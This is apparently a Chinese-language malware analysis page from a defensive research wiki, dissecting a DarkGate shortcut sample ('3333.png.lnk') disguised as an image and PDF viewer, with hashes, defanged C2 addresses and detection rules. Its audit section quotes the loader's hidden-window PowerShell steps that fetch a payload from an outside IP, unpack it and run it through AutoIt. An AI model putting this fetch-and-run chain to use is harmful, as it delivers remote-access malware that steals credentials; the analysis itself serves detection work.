---
title: "Windows DarkGate 127KB 畸形双扩展快捷方式 3333.png.lnk（PDF Viewer 伪装 + 大体量载荷拼接实样）"
type: sample_analysis
track: 其他用户行为诱骗
platform: Windows
family: "DarkGate"
sha256: b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c
first_seen: "2024-12-15"
source_pool: live_malwarebazaar
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\b8a1bbd67a97c7be\\b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.zip"
attack_surface: ["Windows-LNK-cmd-PowerShell-loader", "double-extension-PDF-masquerade"]
coercion_mechanisms: ["fake-PDF-viewer-document-lure"]
evasion_techniques: ["127KB-padded-LNK", "png-extension-double-spoof", "hidden-window-base64-staging"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows DarkGate 127KB 畸形双扩展快捷方式 3333.png.lnk（PDF Viewer 伪装 + 大体量载荷拼接实样）

> **实测定位**：Wave 41 真实在野/权威归档样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c` |
| **原始交付文件名 / 归档** | `3333.png.lnk.d` |
| **归属家族 / 赛道** | `DarkGate` / **密码框诱导**（`Windows`） |
| **首次捕获 / 归档日期** | `2024-12-15`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `127,644` 字节 |
| **本地落盘路径（永久留存）** | [b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b8a1bbd67a97c7be/b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.lnk) |
| **本地归档路径** | [b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.zip) |
| **父级事件档案** | [[[事件] Vidar Stealer 330MB膨胀ISO、TikTok盗版视频与Telegram死信箱C2]] |

## 2. 核心发现摘要

127.6 KB 大体量 **`DarkGate`** 快捷方式实样 `3333.png.lnk`（`b8a1bbd6`，关联 C2 `154[.]216[.]16[.]83` / `2[.]58[.]56[.]243`）。常规 Windows `.lnk` 仅 1–3 KB，本样本通过尾部填充与载荷附加膨胀至 **127 KB**，表面文件名冒充图片 `3333.png`，内部注释却伪装成 `PDF Viewer`，实际目标直指 `C:\Windows\System32\cmd.exe` 拉起二阶段 `DarkGate` 窃密与远控链。

## 3. 逆向与静态结构实证

- 体量与身份双重异常：127,644 字节巨型 `.lnk`（约为正常快捷方式的 80 倍），文件名仿 `.png` 图片、内部字符串却填 `PDF Viewer`，指向 `Windows\System32\cmd.exe`，构成强矛盾指纹。
- 关联 `DarkGate` 活跃 C2 `154[.]216[.]16[.]83` 与 `2[.]58[.]56[.]243`。

## 4. 完整诱导与攻击链还原

经协作聊天或钓鱼邮件投递伪装图片的 `3333.png.lnk` -> 受害者双击触发 `cmd.exe` -> 拉取并运行 `DarkGate` AutoIt/PE 载荷窃取浏览器凭据、键盘输入与企业会话。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `3B-Agent`
- **攻击面标签**：`Windows-LNK-Cmd-Loader`, `Windows-DoubleExtension-Masquerade`
- **诱导心理机制**：`fake-png-and-pdf-viewer-lure`
- **对抗逃逸特征**：`127kb-padded-lnk-file`, `png-lnk-double-extension`, `pdf-viewer-description-spoof`
- **分层落地判定**：`SG` 针对 `>20 KB` 异常膨胀 `.lnk` 叠加 `.png.lnk` 双扩展名且指向 `cmd.exe` 直接判黑；`HSDR` 阻断 `explorer.exe` 借快捷方式派生 `cmd.exe` 外联裸 IP 拉取 AutoIt 载荷。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 内嵌的 cmd 命令行与 Base64 脚本均为明文可解，可直接提取 `powershell -WindowStyle Hidden`、远程取件 URL、AutoIt3 启动参数，静态字节层具备实证可解性。
- **落盘二进制精确校验**：`SHA-256 = b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b8a1bbd67a97c7be/b8a1bbd67a97c7be7c3bedcd6cca79840c836b89f647aa47de8b8aa19c24965c.lnk)

**实证复核摘要**：该 127,644 字节 LNK 通过双扩展（伪 `.png`）与 `PDF Viewer` 描述字段诱导点击，实际以 `cmd.exe /c powershell -WindowStyle Hidden` 解码内嵌 Base64，从 `hxxp://2[.]58[.]56[.]243/` 拉取 PDF 诱饵与 ZIP 载荷，落地后用 AutoIt3 解释 `script[.]a3x` 完成 DarkGate 风格加载。全链 IOC 与命令均在 LNK 明文字节内可复现，属字节级可验证样本。但其诱骗面为“伪文档/伪看图器”，并不存在银行卡覆盖层、网页登录框或系统级假密码弹窗，因此不应计入“密码框诱导”子赛道，宜改归 RAT 加载器投递子赛道。

**本地磁盘实测证据锚点**：
- LNK 目标命令为 `C:\Windows\System32\cmd[.]exe`，参数 `/c powershell -WindowStyle Hidden -Command "...FromBase64String('...')"` 直连 `Invoke-Expression`，为典型隐藏窗口无文件投递
- Base64 解出的脚本明文含 `Invoke-WebRequest 'hxxp://2[.]58[.]56[.]243/FinaFlow[.]pdf'` 与 `Invoke-WebRequest 'hxxp://2[.]58[.]56[.]243/APtCHs[.]zip'`，随后 `ZipFile::ExtractToDirectory` 解包
- 解包后执行 `Start-Process "$appdata\AutoIt3[.]exe" "$appdata\script[.]a3x"`，即经 AutoIt 解释器加载编译脚本，且 LNK 描述字段伪装为 `PDF Viewer`、伪装文件名含 `Document[.]pdf`

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 称关联 C2 `154[.]216[.]16[.]83`，但该 IP 未出现在 ground_truth 的 LNK 字符串或解码载荷中，属无法本地验证的延续性 IOC
- 原 MD 标注 solvable_layers 含 SG 成立，但将其置于“密码框诱导”赛道缺少依据：实测无任何密码输入框/凭据采集 UI
<!-- CLAUDE_AUDIT_END -->
